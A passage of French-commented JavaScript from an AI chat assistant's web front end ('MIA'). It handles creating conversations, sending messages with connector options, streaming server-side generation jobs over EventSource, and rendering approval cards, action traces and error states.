    else sendBtn.title = mac ? t('Envoyer (⌘ + Entrée)') : t('Envoyer (Ctrl + Entrée)');
})();

// ---- Envoi du formulaire ----
document.getElementById('chatForm')?.addEventListener('submit', e => {
    e.preventDefault();
    submitForm();
});

// ---- Stop : abandon de la génération courante (chat normal ou regenerate/outils) ----
stopBtn?.addEventListener('click', abortVisibleStream);

// ---- Créer une conversation (helper partagé) ----
async function createConversation() {
    const fd = new FormData();
    const selectedProfileId = profileSel?.value || '';
    fd.append('llm', llmSelect?.value || 'openai');
    fd.append('profile_id', selectedProfileId);
    if (!selectedProfileId) {
        fd.append('start_mode', 'llm_only');
    }
    // Bases cochées avant l'existence de la conversation : elles voyagent dans
    // CE POST. Un appel séparé après coup courrait contre le worker, qui peut
    // lire la table dès l'enfilage du job du premier message.
    window.kbDraftAppend?.(fd);
    let res;
    try {
        // JSON : seul l'identifiant sert ici. Suivre la redirection ferait
        // fabriquer toute la page de la conversation avant de pouvoir répondre.
        res = await fetchWithSessionGuard('/chat/new', { method: 'POST', headers: { 'X-CSRF-Token': csrfToken, 'Accept': 'application/json' }, body: fd });
    } catch (err) {
        if (err instanceof Error && err.message === 'SESSION_EXPIRED') return false;
        throw err;
    }
    // Session perdue : la barrière CSRF répond avant l'authentification (403),
    // seule une vérification dédiée peut le dire.
    if (!res.ok && !await ensureSessionActive()) return false;
    const created = await res.json().catch(() => null);
    const newId = created && created.id ? String(created.id) : '';
    if (newId) {
        document.getElementById('convId').value = newId;
        visibleConvId = newId;
        history.replaceState({ convId: newId }, '', `/chat/${newId}`);
        document.getElementById('chatToolbar')?.style.removeProperty('display');
        // L'outil engagé avant l'existence de la conversation la suit : sans
        // ce report, le choix resterait attaché au brouillon et serait perdu
        // dès le premier message.
        window.carryToolChoiceToConversation?.();
        // Le serveur les a enregistrées : le brouillon a fait son office.
        window.kbDraftClear?.();
        addConvToSidebar(newId, t('Nouvelle conversation'), llmSelect?.value || '');
        updateTopToolbarMeta({ historyCount: 0 });
        applyConversationCreditsTotal(0);
        return true;
    }
    showToast(t('Impossible de contacter le serveur. Vérifiez votre connexion puis réessayez.'), 'error');
    return false;
}

/**
 * Options d'un tour posées sur la requête — envoi ET régénération (le serveur
 * les lit par turnOptionsFromPost) : interrupteurs du menu « + », conversation
 * vocale, fuseau du navigateur, ce qui part de l'entreprise. Une régénération
 * rejoue ainsi la demande avec les mêmes sources qu'un envoi.
 */
function appendTurnOptions(fd) {
    fd.append('web_access', document.getElementById('webAccessToggle')?.checked ? '1' : '0');
    fd.append('drive_access', document.getElementById('driveAccessToggle')?.checked ? '1' : '0');
    fd.append('gmail_access', document.getElementById('gmailAccessToggle')?.checked ? '1' : '0');
    fd.append('outlook_access', document.getElementById('outlookAccessToggle')?.checked ? '1' : '0');
    fd.append('calendar_access', document.getElementById('calendarAccessToggle')?.checked ? '1' : '0');
    fd.append('mscalendar_access', document.getElementById('mscalendarAccessToggle')?.checked ? '1' : '0');
    fd.append('tasks_access', document.getElementById('tasksAccessToggle')?.checked ? '1' : '0');
    fd.append('mstodo_access', document.getElementById('mstodoAccessToggle')?.checked ? '1' : '0');
    fd.append('teams_access', document.getElementById('teamsAccessToggle')?.checked ? '1' : '0');
    fd.append('sharepoint_access', document.getElementById('sharepointAccessToggle')?.checked ? '1' : '0');
    // Message dicté en conversation vocale : la réponse sera lue à voix haute,
    // le serveur demande au modèle une réponse orale (courte, sans mise en forme).
    fd.append('voice_mode', voiceModeActive ? '1' : '0');
    fd.append('slack_access', document.getElementById('slackAccessToggle')?.checked ? '1' : '0');
    // Connecteurs MCP personnalisés allumés : leurs identifiants (le serveur
    // revérifie chacun).
    document.querySelectorAll('input[data-mcp-id]').forEach(i => {
        if (i.checked && !i.disabled) fd.append('mcp_access[]', i.dataset.mcpId);
    });
    // « Laisser MIA choisir » : l'interrupteur du menu « + » — et, en
    // conversation vocale, d'office dès qu'il est proposé (présent dans la
    // page = permis par l'administrateur, un compte au moins relié) : à la
    // voix, personne n'ouvre le menu pour cocher un connecteur. Le serveur
    // reste juge (réglage, modèle à outils, comptes reliés), et rien ne
    // s'écrit sans la carte d'approbation.
    const autoConnectors = document.getElementById('connectorsAutoToggle');
    fd.append('connectors_auto', (autoConnectors?.checked || (voiceModeActive && !!autoConnectors)) ? '1' : '0');
    fd.append('tz', clientTimeZone());
    // Modèle et logo de l'entreprise (cases « Embarquer ») : une version
    // soignée choisie avant l'écriture part avec ce choix.
    const companyRefs = window.MiaFiles?.companyRefs?.() || { template: true, logo: true };
    fd.append('company_template', companyRefs.template ? '1' : '0');
    fd.append('company_logo', companyRefs.logo ? '1' : '0');
}

/**
 * Envoi du composer. Rend `true` quand une réponse de chat est en route
 * (job attaché), `'tool'` quand le message est parti vers un outil de
 * génération (rien à lire pour la conversation vocale), `false` sinon
 * (rien à envoyer, refus du serveur, annulation) — la conversation vocale
 * s'en sert pour savoir si elle attend une réponse ou se remet à écouter.
 *
 * `override.text` : message envoyé À LA PLACE du champ de saisie — un choix
 * touché sous une réponse (sendChoiceAnswer). Le brouillon et les fichiers en
 * attente restent alors dans le composer : ils n'ont rien à voir avec le choix.
 */
async function submitForm(override = null) {
    const fromChoice = !!override && typeof override.text === 'string';
    const text = fromChoice ? override.text.trim() : msgInput.value.trim();
    if (!text && (fromChoice || pendingFiles.length === 0)) return false;
    // Photographie synchrone AVANT tout : le champ est vidé plus bas, et le
    // débounce de 400 ms pourrait alors écraser le brouillon avec du vide
    // pendant que l'envoi échoue. Purgé seulement à l'acceptation serveur.
    if (!fromChoice) commitComposerDraft(text);

    // Mode outil de génération (image, HTML, carte, présentation ou vidéo).
    // Un seul état : l'outil engagé au menu « + » — que l'utilisateur l'ait
    // choisi lui-même ou approuvé depuis la bannière de suggestion, qui arme
    // le picker et rien d'autre. Il RESTE engagé après l'envoi (on affine sa
    // production message après message) jusqu'à ce qu'il soit éteint.
    const activeTool = selectedTool;
    if (activeTool && text) {
        if (!await ensureSessionActive()) return false;
        if (activeTool.type === 'image') await submitImagine(text, activeTool.id);
        else if (activeTool.type === 'map') await generateMap(text, activeTool.id);
        // La présentation ne génère rien tout de suite : elle ouvre son volet
        // sur les options, et l'utilisateur valide un plan avant construction.
        else if (activeTool.type === 'presentation') {
            // Jamais d'appel optionnel silencieux ici : si deck.js n'a pas pu
            // s'initialiser, l'envoi doit le DIRE plutôt que de ne rien faire.
            if (typeof window.Deck?.start !== 'function') {
                showToast(t('Outil présentation indisponible — rechargez la page.'), 'error');
                return false;
            }
            window.Deck.start(text, activeTool);
        }
        else if (activeTool.type === 'html') await generateHtml(text, activeTool.id);
        else if (activeTool.type === 'html_illustrated') {
            // Itération : une page existe déjà dans la conversation — le job
            // repart d'elle et conserve ses images ; re-demander outil image
            // et style à chaque ajustement serait du bruit.
            if (conversationHasGeneratedHtml()) {
                await generateHtml(text, activeTool.id);
            } else {
                const pick = await promptIllustratedImageTool(activeTool);
                if (!pick) return false; // annulé — outil engagé et texte conservés
                await generateHtml(text, activeTool.id, pick.imageToolId, pick.style);
            }
        }
        else if (activeTool.type === 'video') {
            const videoSettings = await promptVideoSettings(activeTool);
            if (!videoSettings) return false; // annulé — outil engagé et texte conservés
            await generateVideo(text, activeTool.id, videoSettings);
        }
        window.ToolSuggest?.clearAfterSend?.();
        return 'tool';
    }
    // Envoi normal : une suggestion non approuvée est un refus implicite du
    // message courant (sans mémorisation session).
    window.ToolSuggest?.clearAfterSend?.();

    // Snapshot des fichiers avant clearFiles() — aucun pour un choix touché.
    const snapshotFiles = fromChoice ? [] : [...pendingFiles];

    // L'écran réagit AVANT le réseau : le message et l'attente de MIA sont là
    // dès l'envoi, sur l'accueil comme dans une conversation. La session n'est
    // plus vérifiée d'abord — un aller-retour pour rien : /chat/new et /send la
    // contrôlent, et cancelTurn défait l'affichage s'ils refusent.
    const userEl = appendMessage('user', text, snapshotFiles);
    if (!fromChoice) {
        msgInput.value = '';
        msgInput.style.height = 'auto';
        clearFiles();
    }
    sendBtn.disabled = true;

    // Placeholder assistant
    const assistantEl = appendMessage('assistant', '', [], true);

    const cancelTurn = () => {
        assistantEl.closest('.message')?.remove();
        userEl.closest('.message')?.remove();
        if (!fromChoice) {
            msgInput.value = text;
            msgInput.dispatchEvent(new Event('input', { bubbles: true }));
            restoreFiles(snapshotFiles);
        }
        sendBtn.disabled = msgInput.value.trim() === '' && pendingFiles.length === 0;
    };

    // Pas encore de conversation ? on en crée une
    if (!convId()) {
        let created = false;
        try {
            created = await createConversation();
        } catch (_err) {
            showToast(t('Impossible de contacter le serveur. Vérifiez votre connexion puis réessayez.'), 'error');
        }
        if (!created) {
            cancelTurn();
            return false;
        }
    }

    const currentConvId = convId();

    const fd = new FormData();
    fd.append('message', text);
    fd.append('llm', llmSelect?.value || 'openai');
    appendTurnOptions(fd);
    snapshotFiles.forEach(f => fd.append('file_tokens[]', f.token));

    // La requête n'attend PLUS la réponse du modèle : elle enfile un job et
    // rend la main. La génération vit côté serveur — quitter la page, changer
    // de conversation ou recharger ne l'interrompt plus.
    let response;
    try {
        response = await fetchWithSessionGuard(`/chat/${currentConvId}/send`, {
            method: 'POST', headers: { 'X-CSRF-Token': csrfToken }, body: fd,
        });
    } catch (err) {
        if (err instanceof Error && err.message === 'SESSION_EXPIRED') {
            cancelTurn();
            return false;
        }
        renderInlineError(assistantEl, {
            kind: 'network',
            title: t('Connexion impossible'),
            message: t('Impossible de contacter le serveur. Vérifiez votre connexion puis réessayez.'),
        });
        sendBtn.disabled = msgInput.value.trim() === '' && pendingFiles.length === 0;
        return false;
    }

    const payload = await response.json().catch(() => ({}));
    if (!response.ok) {
        // Session perdue : la barrière CSRF répond avant l'authentification.
        if (response.status === 403 && !await ensureSessionActive()) {
            cancelTurn();
            return false;
        }
        if (response.status === 429 && handleQuotaExceededPayload(payload)) {
            assistantEl.closest('.message')?.remove();
        } else {
            renderInlineError(assistantEl, {
                kind: response.status >= 500 ? 'server' : 'bad_request',
                title: response.status >= 500 ? t('Erreur du serveur') : t('Demande refusée par le serveur'),
                message: payload.error || t('Le serveur a répondu avec une erreur (HTTP {code}). Réessayez ou reformulez votre demande.', { code: response.status }),
            });
        }
        sendBtn.disabled = msgInput.value.trim() === '' && pendingFiles.length === 0;
        return false;
    }
    if (!payload.job_id) {
        renderInlineError(assistantEl, {
            kind: 'server',
            title: t('Génération impossible'),
            message: t('La génération n\'a pas pu être lancée. Réessayez.'),
        });
        sendBtn.disabled = msgInput.value.trim() === '' && pendingFiles.length === 0;
        return false;
    }

    // Message accepté (job créé, message user persisté côté serveur) : le
    // brouillon a rempli son office — sauf pour un choix touché, qui ne l'a
    // pas envoyé.
    if (!fromChoice) clearComposerDraft();
    attachChatJob(payload.job_id, currentConvId, assistantEl);
    return true;
}

/**
 * Fin d'un tour de chat asynchrone (réponse complète, interrompue ou perdue) :
 * évènement DOM pour qui veut enchaîner — la conversation vocale, qui lit la
 * réponse pendant qu'elle s'écrit, y apprend comment elle s'est terminée.
 * Émis une seule fois par tour, depuis les deux clôtures (payload `done`,
 * fermeture du flux), avec la génération concernée (`jobId`) : une réponse
 * arrêtée qui se clôt en retard ne passe jamais pour celle du tour suivant.
 */
function notifyChatTurnEnded(cidStr, detail) {
    document.dispatchEvent(new CustomEvent('mia:chat-turn-ended', {
        detail: Object.assign({ convId: String(cidStr) }, detail),
    }));
}

/**
 * Titre de l'encadré d'erreur d'un tour (« Crédit épuisé chez … », « Service
 * surchargé »), ou '' quand le tour n'a pas échoué sur une erreur de modèle.
 * La conversation vocale le reprend dans son message de fin : qui écoute sans
 * regarder l'écran n'apprend rien d'un « la réponse est en erreur ».
 */
function turnErrorTitle(state) {
    const title = state && state.errorPayload ? state.errorPayload.title : '';
    return typeof title === 'string' ? title.trim() : '';
}

// =========================================================
// GESTION DES STREAMS EN ARRIÈRE-PLAN
// =========================================================

/**
 * Applique UN évènement de génération de chat à l'état d'un flux.
 *
 * Partagé par l'envoi et la régénération (job `chat`, EventSource
 * rattachable) : le rendu reste STRICTEMENT le même.
 */
function applyChatStreamEvent(state, cidStr, json) {
    // Quota basculé pendant l'attente en file : la génération n'a pas démarré.
    if (json.quota_exceeded) {
        state.done = true;
        state.hadError = true;
        if (cidStr === String(visibleConvId)) {
            state.el?.closest('.message')?.remove();
        }
        handleQuotaExceededPayload(json);
        notifyChatTurnEnded(cidStr, { status: 'quota', jobId: state.jobId || null, msgId: null, hadError: true });
        return;
    }

    if (json.hint && cidStr === String(visibleConvId)) {
        showFilesHint(json.hint);
    }

    if (json.phase) {
        state.currentPhase = json.phase;
        if (state.el && cidStr === String(visibleConvId)) {
            updateStreamPhase(state.el, json.phase);
        }
    }

    if (json.chunk) {
        state.rawText += json.chunk;
        if (state.el && cidStr === String(visibleConvId)) {
            // Premier chunk : on retire le bandeau de phase pour laisser la place au texte
            state.el.querySelector('.stream-phase')?.remove();
            state.el.dataset.raw = state.rawText;
            scheduleStreamingMarkdownRender(state.el);
        }
        // La conversation vocale lit la réponse PENDANT qu'elle s'écrit : un
        // nouveau fragment peut compléter la phrase qu'elle attend.
        document.dispatchEvent(new CustomEvent('mia:chat-progress', { detail: { convId: cidStr, jobId: state.jobId || null } }));
    }

    // Bascule sur LLM de secours : le primaire est tombé avant le
    // 1er token. On informe l'utilisateur via toast — le badge final
    // sera posé par l'événement `done` (cohérent avec la facturation).
    if (json.llm_fallback) {
        if (cidStr === String(visibleConvId)) {
            announceLlmFallback(json.llm_fallback);
        }
    }

    // Erreur API capturée par le serveur : on remplace la bulle en
    // cours par un bloc d'erreur propre (jamais de chunk brut).
    if (json.llm_error) {
        state.hadError = true;
        state.errorPayload = json.llm_error;
        if (state.el && cidStr === String(visibleConvId)) {
            renderInlineError(state.el, json.llm_error);
            sendBtn.disabled = msgInput.value.trim() === '' && pendingFiles.length === 0;
        }
    }

    // Image générée par l'assistant via function-calling : on l'insère
    // en markdown dans la bulle en cours (même ordre que la persistance
    // serveur, qui ajoute le même markdown au message assistant).
    if (json.tool_image && json.tool_image.url) {
        state.rawText += '\n\n![' + t('Image générée') + '](' + json.tool_image.url + ')\n\n';
        state.hasToolImage = true; // une réponse avec image n'est jamais coupée au Stop
        if (state.el && cidStr === String(visibleConvId)) {
            state.el.querySelector('.stream-phase')?.remove();
            state.el.dataset.raw = state.rawText;
            scheduleStreamingMarkdownRender(state.el);
        }
    }

    // Écriture Google Drive demandée par l'assistant : carte
    // d'approbation insérée sous la bulle (hors .msg-content, qui
    // est re-rendu à chaque delta markdown et l'écraserait).
    if (json.drive_confirm && json.drive_confirm.id) {
        if (state.el && cidStr === String(visibleConvId)) {
            state.el.querySelector('.stream-phase')?.remove();
            const body = state.el.closest('.msg-body') || state.el.parentElement;
            renderDriveConfirmCard(body, json.drive_confirm);
            syncDriveBatchBar();
        }
    }

    // Proposition révisée : la carte d'avant est close côté serveur.
    if (json.drive_superseded && Array.isArray(json.drive_superseded.ids)) {
        json.drive_superseded.ids.forEach(markDriveCardSuperseded);
        syncDriveBatchBar();
    }

    // Pièce d'un workflow mise à jour depuis la discussion (WorkflowChat) :
    // la carte de validation se redessine avec la nouvelle version — la
    // personne approuve ce qu'elle voit.
    if (json.drive_card_update && json.drive_card_update.id) {
        refreshDriveCard(json.drive_card_update.id, json.drive_card_update.preview);
    }

    // Tâche programmée « sans validation » : relevé des actions effectuées,
    // tenu à jour pendant le tour et posé AVANT la réponse en cours — en
    // base, il est créé avant elle (cf. upsertAutoRecord).
    if (json.auto_record && json.auto_record.id) {
        state.autoRecord = json.auto_record;
        if (state.el && cidStr === String(visibleConvId)) {
            upsertAutoRecord(state.el, json.auto_record);
        }
    }

    // Mémoire long terme mise à jour depuis le chat.
    if (json.memory_saved) {
        if (state.el && cidStr === String(visibleConvId)) {
            const body = state.el.closest('.msg-body') || state.el.parentElement;
            renderMemoryChip(body, json.memory_saved);
        }
    }

    // Action effectuée par l'assistant (recherche KB/Internet, lecture d'un
    // connecteur…) : empilée dans l'état du flux (survit à un changement de
    // conversation) et rendue en tête de la bulle si elle est visible. Émise
    // aussi en évènement DOM : la conversation vocale l'annonce à voix haute.
    // Appel d'outil qui COMMENCE : ligne « en cours » (animée) en bas de la
    // pile, remplacée par la ligne terminée à l'arrivée de `action`.
    if (json.action_start) {
        state.running = state.running || [];
        state.running.push(json.action_start);
        if (state.el && cidStr === String(visibleConvId)) {
            const body = state.el.closest('.msg-body') || state.el.parentElement;
            renderActionTrace(body, state.actions || [], state.running);
        }
    }

    if (json.action) {
        state.actions = state.actions || [];
        state.actions.push(json.action);
        if (Array.isArray(state.running)) {
            const k = state.running.findIndex(r => r && r.t === json.action.t);
            if (k >= 0) state.running.splice(k, 1);
        }
        if (state.el && cidStr === String(visibleConvId)) {
            const body = state.el.closest('.msg-body') || state.el.parentElement;
            renderActionTrace(body, state.actions, state.running || []);
        }
        document.dispatchEvent(new CustomEvent('mia:chat-action', { detail: { convId: cidStr, jobId: state.jobId || null, action: json.action } }));
    }

    // Note d'avancement du modèle entre deux outils (Claude récents) : une
    // ligne vivante sous la pile, remplacée à chaque note, retirée à la fin.
    if (typeof json.progress === 'string' && json.progress !== '') {
        state.progress = json.progress;
        if (state.el && cidStr === String(visibleConvId)) {
            renderProgressNote(state.el.closest('.msg-body') || state.el.parentElement, state.progress);
        }
    }

    // Plan de travail affiché (outil plan_de_travail) : carte en tête de la
    // réponse, mise à jour à chaque appel.
    if (json.plan && Array.isArray(json.plan.etapes) && !json.done) {
        state.plan = json.plan;
        if (state.el && cidStr === String(visibleConvId)) {
            renderPlanCard(state.el.closest('.msg-body') || state.el.parentElement, state.plan, true);
        }
    }

    // Après la fin du tour (ChatController::afterTurn) : le titre de la
    // première réponse, rédigé une fois la réponse affichée, et le coût du
    // tour relu avec lui — le badge reste celui que le rechargement retrouvera.
    if (json.turn_update && !json.done) {
        if (typeof json.conversation_title === 'string' && json.conversation_title.trim() !== '') {
            applyConversationTitle(cidStr, json.conversation_title.trim());
        }
        if (json.credits !== undefined && json.credits !== null) {
            state.finalCredits = Number(json.credits) || 0;
            if (state.el && cidStr === String(visibleConvId) && !state.hadError) {
                applyLlmBadge(state.el.closest('.message'), state.finalLlmBadge, state.finalCredits, state.finalResponseMs);
            }
        }
        if (cidStr === String(visibleConvId)) {
            if (json.quota_status) applyQuotaStatus(json.quota_status);
            if (json.conversation_credits_total !== undefined && json.conversation_credits_total !== null) {
                applyConversationCreditsTotal(json.conversation_credits_total);
            }
        }
        return;
    }

    if (json.done) {
        // Reprise abandonnée par le serveur (une autre demande l'a suivie) :
        // rien n'a été écrit — la bulle d'attente disparaît, sans annonce.
        if (json.suite_dropped) {
            state.done = true;
            state.turnEndSent = true;
            state.el?.closest('.message')?.remove();
            state.el = null;
            return;
        }
        if (jobNeedsNotification(cidStr)) {
            notifyJobDone(t('MIA a terminé sa réponse.'), cidStr);
        }
        state.finalQuotaStatus = json.quota_status || null;
        state.finalConversationCredits = Number(json.conversation_credits_total ?? 0);
        if (json.msg_id && state.el) {
            state.el.dataset.messageId = String(json.msg_id);
            state.el.closest('.message')?.setAttribute('data-message-id', String(json.msg_id));
        }
        // Trace complète re-servie par le serveur : couvre l'attache tardive
        // (events purgés → seul le payload final est rejoué). Plus aucune
        // ligne « en cours » ni note d'avancement : le tour est fini.
        state.running = [];
        state.progress = '';
        if (state.el && cidStr === String(visibleConvId)) {
            const body = state.el.closest('.msg-body') || state.el.parentElement;
            renderActionTrace(body, Array.isArray(json.actions) && json.actions.length ? json.actions : (state.actions || []), []);
            renderProgressNote(body, '');
            // Plan clos (ou le dernier reçu) : la réponse est finie, plus rien ne tourne.
            const finalPlan = json.plan && Array.isArray(json.plan.etapes) ? json.plan : state.plan;
            if (finalPlan) renderPlanCard(body, finalPlan, false);
            if (json.suite) body.closest('.message')?.setAttribute('data-suite', String(json.suite));
            if (json.polish_offer) body.closest('.message')?.setAttribute('data-polish-offer', String(json.polish_offer));
            // Attache tardive : le relevé re-servi par le payload final.
            if (json.auto_record && json.auto_record.id) upsertAutoRecord(state.el, json.auto_record);
        }
        if (Array.isArray(json.actions) && json.actions.length) {
            state.actions = json.actions;
        }
        if (json.plan) state.plan = json.plan;
        state.suite = json.suite || null;
        state.done = true;
        state.finalLlmBadge = json.llm_badge || null;
        state.finalCredits  = Number(json.credits ?? 0);
        state.finalResponseMs = Number(json.response_ms ?? 0);
        // Mise à jour du titre de conversation si le serveur en a
        // généré un (LLM résumé, 1er échange uniquement).
        if (typeof json.conversation_title === 'string' && json.conversation_title.trim() !== '') {
            applyConversationTitle(cidStr, json.conversation_title.trim());
        }
        if (state.el && cidStr === String(visibleConvId)) {
            applyQuotaStatus(json.quota_status || null);
            applyConversationCreditsTotal(json.conversation_credits_total ?? 0);
            if (state.hadError && state.errorPayload) {
                // Réponse en erreur : bloc d'erreur propre, pas de badge LLM.
                renderInlineError(state.el, state.errorPayload);
            } else {
                // Sources web du tour (agent_json.web ; Gemini et Mistral : en
                // direct seulement) : posées AVANT le rendu final, qui en fait
                // la pastille.
                if (json.web && typeof json.web === 'object') state.el.dataset.web = JSON.stringify(json.web);
                finalizeAssistantMessage(state.el);
                applyLlmBadge(state.el.closest('.message'), state.finalLlmBadge, state.finalCredits, state.finalResponseMs);
                // Icônes et extraits lus en tâche de fond : relus quelques fois.
                if (json.web && json.web.pending && json.msg_id) window.MiaWebSources?.poll(json.msg_id, state.el);
            }
            sendBtn.disabled = msgInput.value.trim() === '' && pendingFiles.length === 0;
        }
        // Arrêt cliqué juste après la fin (stopChatJobNow) : la fin du tour
        // a déjà été annoncée, une seconde ferait relancer la conversation vocale.
        if (!state.turnEndSent) {
            notifyChatTurnEnded(cidStr, { status: 'done', jobId: state.jobId || null, msgId: json.msg_id || null, hadError: !!state.hadError, errorTitle: turnErrorTitle(state) });
        }
        if (cidStr === String(visibleConvId)) syncContinueButton();
        // Version soignée choisie avant la rédaction : la réalisation est
        // partie dès la réponse écrite (PolishOffer) — sa carte se pose sous
        // la réponse, et son job est suivi comme un clic sur la carte.
        if (Array.isArray(json.native_runs)) {
            json.native_runs.forEach(run => {
                if (!run) return;
                if (run.message && cidStr === String(visibleConvId)) showDriveOutcome(run);
                if (run.job_id) attachJob(String(run.job_id), { type: String(run.job_type || 'native_deck'), convId: cidStr });
            });
        }
        if (json.native_error && cidStr === String(visibleConvId)) showToast(String(json.native_error), 'error');
        // Question de MIA (mémoire) : une carte discrète sous la réponse,
        // écrite par le serveur (memory-question.js).
        if (json.memory_question && cidStr === String(visibleConvId)) window.MiaMemoryQuestion?.attach(json.memory_question);
        // Tables de travail du tour : la puce de la zone de saisie suit, et la
        // réponse reçoit sa ligne « Voir » (work-tables.js).
        if (json.tables && cidStr === String(visibleConvId)) window.MiaTables?.afterTurn(state.el?.closest('.message') || null, json.tables);
    }
}
/**
 * Rattache l'affichage à une génération de chat qui tourne CÔTÉ SERVEUR.
 *
 * L'état est enregistré dans `activeStreams` comme un flux classique : le
 * rebranchement au changement de conversation, l'indicateur de la sidebar et la
 * bascule Envoyer/Stop fonctionnent sans code en double. Seul le transport
 * change (EventSource rattachable au lieu d'un flux HTTP tenu par l'onglet).
 *
 * Pas de watchdog ici : le serveur garantit un `job_end` (synthétisé depuis le
 * statut, et le reaper échoue un job orphelin en moins de deux minutes). Le
 * relancer côté client dupliquerait la génération.
 */
function attachChatJob(jobId, cid, assistantEl) {
    const cidStr = String(cid);
    const state = {
        rawText: '', done: false, finalQuotaStatus: null, finalConversationCredits: null,
        el: assistantEl, currentPhase: 'analyzing', controller: null, aborted: false,
        jobId: String(jobId), es: null, errors: 0,
    };
    activeStreams.set(cidStr, state);
    updateStreamingIndicator(cidStr, true);
    if (cidStr === String(visibleConvId)) refreshSendStopUi();
    signalJobsChanged();

    const apply = (json) => {
        if (state.stopping) { applyStoppedChatEvent(state, cidStr, json); return; }
        if (json.job_end) { finishChatJobStream(state, cidStr, String(json.status || 'done')); return; }
        applyChatStreamEvent(state, cidStr, json);
    };
    const es = new EventSource(`/jobs/${jobId}/stream`);
    state.es = es;
    es.onmessage = (ev) => {
        state.errors = 0;
        let json;
        try { json = JSON.parse(ev.data); } catch (_p) { return; }
        if (state.stopping) { apply(json); return; }
        // La réponse finit de s'écrire AVANT de se conclure : les dernières
        // lettres ne doivent pas apparaître d'un bloc au remplacement final.
        // Les évènements arrivés entre-temps gardent leur ordre.
        if (state.held) { state.held.push(json); return; }
        if ((json.done || json.job_end) && window.MiaStream.isWriting(state.el)) {
            state.held = [json];
            window.MiaStream.drain(state.el, () => {
                const held = state.held || [];
                state.held = null;
                held.forEach(apply);
            });
            return;
        }
        // Repère de ce que l'écran a reçu (= montré, au clic Stop) : le
        // serveur coupe la réponse enregistrée à cet évènement.
        const seq = Number(ev.lastEventId || 0);
        if (seq > 0) state.lastSeq = seq;
        apply(json);
    };
    es.onerror = () => {
        // Réponse arrêtée à l'écran : le flux n'est plus écouté que pour sa
        // clôture. Une coupure n'a rien à défaire — surtout pas l'indicateur
        // d'une réponse suivante déjà lancée dans la même conversation.
        if (state.stopping) {
            state.errors += 1;
            if (state.errors >= 6) { try { es.close(); } catch (_e) {} }
            return;
        }
        if (state.done) { finishChatJobStream(state, cidStr, 'done'); return; }
        // EventSource se reconnecte seul ; on n'abandonne qu'après plusieurs
        // échecs d'affilée (session expirée, route injoignable).
        state.errors += 1;
        if (state.errors >= 6) finishChatJobStream(state, cidStr, 'lost');
    };
    return state;
}

/** Clôture l'affichage d'une génération de chat asynchrone. */
function finishChatJobStream(state, cidStr, status) {
    try { state.es?.close(); } catch (_e) {}
    updateStreamingIndicator(cidStr, false);
    if (activeStreams.get(cidStr) === state) activeStreams.delete(cidStr);
    signalJobsChanged();

    const visible = cidStr === String(visibleConvId);
    // Tour clos sans payload `done` (interrompu, perdu, en erreur) : la
    // conversation vocale doit le savoir pour ne pas attendre une réponse.
    if (!state.done) {
        notifyChatTurnEnded(cidStr, { status: state.aborted ? 'cancelled' : String(status || 'lost'), jobId: state.jobId || null, msgId: null, hadError: !!state.hadError, errorTitle: turnErrorTitle(state) });
    }
    // Tour clos sans `done` : plus rien ne tourne sous la réponse, quelle
    // que soit l'issue (erreur comprise).
    if (!state.done && visible && state.el) endLiveTrace(state);
    // Flux clos sans `done` ni erreur : réponse tronquée côté serveur, ou
    // suivi perdu. On ne laisse JAMAIS le placeholder tourner indéfiniment.
    if (!state.done && !state.hadError && visible && state.el) {
        if (status === 'cancelled' || state.aborted) {
            renderStoppedReply(state);
        } else if (state.rawText.trim() !== '') {
            state.el.querySelector('.stream-phase')?.remove();
            state.el.dataset.raw = state.rawText;
            finalizeAssistantMessage(state.el);
        } else {
            renderInlineError(state.el, status === 'lost' ? {
                kind: 'network',
                title: t('Suivi interrompu'),
                message: t('Le suivi de la réponse a été perdu. Rechargez la page — la génération continue côté serveur.'),
            } : {
                kind: 'server',
                title: t('Génération interrompue'),
                message: t('La génération a été interrompue côté serveur. Réessayez.'),
            });
        }
    }
    state.done = true;
    if (visible) {
        sendBtn.disabled = msgInput.value.trim() === '' && pendingFiles.length === 0;
        refreshSendStopUi();
        // Réponse interrompue ou perdue : ses choix ne seront jamais complétés.
        syncChoicePrompts();
    }
}

/** Met à jour l'indicateur pulsant sur l'item sidebar de la conv. */
function updateStreamingIndicator(cidStr, active) {
    const item = document.querySelector(`.conv-item[data-id="${cidStr}"]`);
    if (item) item.classList.toggle('conv-streaming', active);
}

/** Détecte un message qui ne contient qu'une image markdown (outil "Imagine"). */
const IMAGE_ONLY_MD_RE = /^\s*!\[[^\]]*\]\(([^)]+)\)\s*$/u;

function isImageOnlyText(rawText) {
    return typeof rawText === 'string' && IMAGE_ONLY_MD_RE.test(rawText);
}

function extractImageUrlFromText(rawText) {
    if (typeof rawText !== 'string') return null;
    const m = rawText.match(IMAGE_ONLY_MD_RE);
    return m ? m[1].trim() : null;
}

function buildAssistantActionsHtml(rawText = '') {
    const imageOnly = isImageOnlyText(rawText);
    const copyTitle = imageOnly ? t('Copier l\'image dans le presse-papier') : t('Copier la réponse');
    const trailingBtn = imageOnly
        ? `<button class="msg-action-btn btn-save-image" title="Télécharger l'image sur l'ordinateur">
                <svg width="14" height="14" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2"><path d="M21 15v4a2 2 0 0 1-2 2H5a2 2 0 0 1-2-2v-4"/><polyline points="7 10 12 15 17 10"/><line x1="12" y1="15" x2="12" y2="3"/></svg>Télécharger l'image
            </button>`
        : `<button class="msg-action-btn btn-export-pdf" title="Exporter la réponse en PDF">
                <svg width="14" height="14" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2"><path d="M14 2H6a2 2 0 0 0-2 2v16a2 2 0 0 0 2 2h12a2 2 0 0 0 2-2V8z"/><polyline points="14 2 14 8 20 8"/><path d="M8 13h8"/><path d="M8 17h5"/></svg>Exporter en PDF
            </button>
            <button class="msg-action-btn btn-export-docx" title="Exporter la réponse en Word (.docx)">
                <svg width="14" height="14" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2"><path d="M14 2H6a2 2 0 0 0-2 2v16a2 2 0 0 0 2 2h12a2 2 0 0 0 2-2V8z"/><polyline points="14 2 14 8 20 8"/><path d="M8 13l1 4 1.5-3 1.5 3 1-4"/></svg>Exporter en Word
            </button>`;
    // « Refaire régulièrement » : la demande devient une tâche programmée.
    // Même rendu que templates/partials/message.php — à garder synchronisés.
    const scheduleBtn = (window.SCHEDULES_ENABLED && !imageOnly && rawText && !looksLikeErrorMessage(rawText))
        ? `<button type="button" class="msg-action-btn btn-schedule" title="${escAttr(t('Programmer cette demande pour qu’elle se répète'))}">
                ${scheduleIconSvg(14)}${escHtml(t('Refaire régulièrement'))}
            </button>`
        : '';
